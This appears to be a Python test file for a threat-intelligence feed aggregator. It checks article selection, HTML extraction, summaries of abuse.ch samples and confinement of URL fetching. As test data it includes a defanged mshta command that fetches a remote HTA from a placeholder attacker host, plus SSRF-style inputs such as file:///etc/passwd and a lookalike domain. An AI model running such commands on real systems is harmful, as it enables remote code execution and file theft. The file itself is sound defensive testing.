from datetime import datetime, timedelta, timezone

from huntagent import sources as s

NOW = datetime(2026, 10, 28, 14, 0, tzinfo=timezone.utc)
SINCE = NOW - timedelta(hours=24)


def art(title, kind="research", weight=2, summary=""):
    return {"title": title, "summary": summary, "categories": [], "feed": "F", "kind": kind,
            "weight": weight, "published": NOW, "link": "https://x.test/a", "content": ""}


# ---- audit #1: ranking / selection

def test_offtopic_news_dropped_relevant_news_kept():
    arts = [art("Discord to let search engines index public server messages", "news", 1),
            art("Sony ISP subsidiary data breach exposes 2.5 million customer records", "news", 1),
            art("Volt Typhoon hides zero-day attacks using 'Silent Train' framework", "news", 1),
            art("Microsoft urges Entra ID admins to migrate users to passkeys", "news", 1)]
    kept = [a["title"] for a in s.select_articles(arts)]
    assert kept == ["Microsoft urges Entra ID admins to migrate users to passkeys",
                    "Volt Typhoon hides zero-day attacks using 'Silent Train' framework"]


def test_law_enforcement_news_dropped():
    arts = [art("Nefilim and Hive ransomware affiliate gets 70 months in prison", "news", 1),
            art("Police seize Virtualine bulletproof service tied to ransomware", "news", 1)]
    assert s.select_articles(arts) == []


def test_research_blog_kept_even_without_keywords_but_not_promo():
    arts = [art("Unwrapping Retail Peak Season Cyber Threats", "research", 2),
            art("Join our webinar: product announcement", "research", 2)]
    assert [a["title"] for a in s.select_articles(arts)] == ["Unwrapping Retail Peak Season Cyber Threats"]


def test_fulltext_eligibility_threshold():
    arts = s.select_articles([art("ClickFix lures deliver Lumma via mshta", "research", 2),
                              art("Unwrapping Retail Peak Season Cyber Threats", "research", 2)])
    assert [a["fulltext_eligible"] for a in arts] == [True, False]


# ---- audit #2: extraction

PAGE = """<html><nav>Home News Security</nav><div class="sidebar"><p>Subscribe to our newsletter today now</p></div>
<article><h1>ClickFix returns</h1><p>Home</p><p>News</p>
<p>The actor instructs victims to paste a PowerShell command into the Run dialog.</p>
<p>The actor instructs victims to paste a PowerShell command into the Run dialog.</p>
<pre>mshta.exe hxxps://evil[.]example/x.hta</pre>
<p>October 28, 2026</p></article><footer><p>Copyright notice and all rights reserved forever</p></footer></html>"""


def test_extraction_scoped_to_article_and_deduped():
    text = s.html_to_text(PAGE, 5000)
    assert "Subscribe" not in text and "Copyright" not in text
    assert text.count("paste a PowerShell command") == 1
    assert "mshta.exe hxxps://evil[.]example/x.hta" in text      # short but technical: kept
    assert "\nHome" not in text and "October 28, 2026" not in text  # short chrome dropped


# ---- audit #3: Windows-relevant abuse.ch samples

def test_urlhaus_samples_prefer_windows_tags_and_flag_cap():
    iot = [{"url": f"http://1.2.3.{i}:4000/bin.sh", "tags": ["elf", "mirai"], "threat": "malware_download",
            "date_added": "2026-10-28 10:00:00 UTC", "url_status": "online"} for i in range(990)]
    win = [{"url": f"https://github.com/x/y{i}/raw/a.zip", "tags": ["FakeGit", "SmartLoader", "zip"],
            "threat": "malware_download", "date_added": "2026-10-28 10:00:00 UTC", "url_status": "online"}
           for i in range(10)]
    u = s.summarize_urlhaus(iot + win, SINCE)[0]
    assert u["capped"] is True
    assert u["samples"] and all("github.com" in x["url"] for x in u["samples"])


def test_bazaar_samples_prefer_windows_filetypes():
    rows = [{"sha256_hash": f"{i:064x}", "file_type": "elf", "signature": "Mirai", "tags": []} for i in range(50)]
    rows.append({"sha256_hash": "f" * 64, "file_type": "msi", "signature": "HijackLoader", "tags": ["msi"]})
    m = s.summarize_bazaar(rows)[0]
    assert m["samples"][0]["signature"] == "HijackLoader"
    assert all(x["file_type"] != "elf" for x in m["samples"])


# ---- audit #5: ThreatFox exact window

def test_threatfox_filters_to_window():
    data = [{"malware_printable": "Vidar", "ioc_type": "domain", "ioc": "new.test", "first_seen": "2026-10-28 09:00:00 UTC"},
            {"malware_printable": "Vidar", "ioc_type": "domain", "ioc": "old.test", "first_seen": "2026-10-26 09:00:00 UTC"}]
    fams = s.summarize_threatfox(data, since=SINCE)
    assert fams[0]["count"] == 1 and fams[0]["samples"][0]["value"] == "new.test"


# ---- audit #8: article fetch confined to the feed's own site

def test_same_site():
    assert s.same_site("https://www.microsoft.com/en-us/security/blog/2026/x", "https://www.microsoft.com/en-us/security/blog/feed/")
    assert s.same_site("https://unit42.paloaltonetworks.com/post", "https://unit42.paloaltonetworks.com/feed/")
    assert not s.same_site("http://192.0.2.10:11434/api/tags", "https://redcanary.com/blog/feed/")
    assert not s.same_site("file:///etc/passwd", "https://redcanary.com/blog/feed/")
    assert not s.same_site("https://redcanary.com.evil.test/x", "https://redcanary.com/blog/feed/")


# --- review 2026-12-23: a long catch-up window is longer than some sources can reach

class _Resp:
    def __init__(self, data):
        self.data = data

    def raise_for_status(self):
        pass

    def json(self):
        return self.data


class _Http:
    def __init__(self, replies):
        self.replies, self.calls = list(replies), []

    def get(self, url, **kw):
        self.calls.append((url, kw))
        return _Resp(self.replies[len(self.calls) - 1])

    post = get


def _page(more):
    return {"results": [{"id": "p", "name": "pulse", "modified": "2026-10-28T10:00:00"}],
            "next": "https://otx.example/next" if more else None}


def test_otx_says_when_the_page_cap_left_part_of_the_window_unread():
    r = s.fetch_otx("key", NOW - timedelta(days=10), _Http([_page(True)] * 4))
    assert r.ok and len(r.items) == 4
    assert "not fetched" in r.partial and "not fetched" in r.note


def test_otx_that_reached_the_end_of_the_window_reports_nothing():
    r = s.fetch_otx("key", SINCE, _Http([_page(True), _page(False)]))
    assert r.ok and r.partial == "" and r.note == "2 subscribed pulses"


def test_threatfox_says_when_the_window_is_longer_than_the_api_reaches():
    http = _Http([{"query_status": "ok", "data": []}])
    r = s.fetch_threatfox("key", NOW - timedelta(days=10), NOW, http)
    assert http.calls[0][1]["json"]["days"] == 7
    assert "7 days" in r.partial and "10" in r.partial and "7 days" in r.note


def test_threatfox_inside_its_reach_reports_nothing():
    r = s.fetch_threatfox("key", SINCE, NOW, _Http([{"query_status": "ok", "data": []}]))
    assert r.partial == "" and "IOCs in window" in r.note
